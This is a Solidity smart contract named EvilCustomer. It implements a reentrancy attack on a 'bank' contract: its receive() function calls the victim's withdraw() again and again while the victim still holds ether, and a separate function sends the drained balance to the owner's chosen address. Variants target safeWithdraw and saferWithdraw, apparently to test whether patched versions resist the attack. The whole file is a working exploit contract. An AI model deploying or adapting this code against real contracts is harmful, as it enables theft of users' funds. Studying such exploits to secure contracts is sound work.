// SPDX-License-Identifier: GPL-3.0
pragma solidity >=0.6.0 <0.9.0;

contract EvilCustomer {
    address victim;
    address payable owner;

    constructor(address _victim) payable {
        victim = _victim;
        owner = payable(msg.sender);
    }

    receive() external payable {
        if (msg.sender == victim && address(victim).balance > 0) {
            (bool success, ) = victim.call(abi.encodeWithSignature("withdraw()"));
            require(success, "Reentrancy step failed");
        }
    }

    function updateVictim(address _victim) public  {
        require(tx.origin == owner, "Not owner");
        victim = _victim;
    }

    function depositToBank(uint256 amount) public {
        uint256 _amount = amount * 1e18;
        (bool success, ) = victim.call{value: _amount}(abi.encodeWithSignature("deposit()"));
        require(success, "Deposit failed");
    }

    function withdrawFromBank() public {
        (bool success, ) = victim.call(abi.encodeWithSignature("withdraw()"));
    }

    function withdrawFromBank2() public {
        (bool success, ) = victim.call(abi.encodeWithSignature("safeWithdraw()"));
    }

    function withdrawFromBank3() public {
        (bool success, ) = victim.call(abi.encodeWithSignature("saferWithdraw()"));
    }

    function depositFromUser() public payable {}

    function withdrawToUser(address payable dest) public {
        require(tx.origin == owner, "Not owner");
        uint256 amount = address(this).balance;
        dest.transfer(amount);
    }
}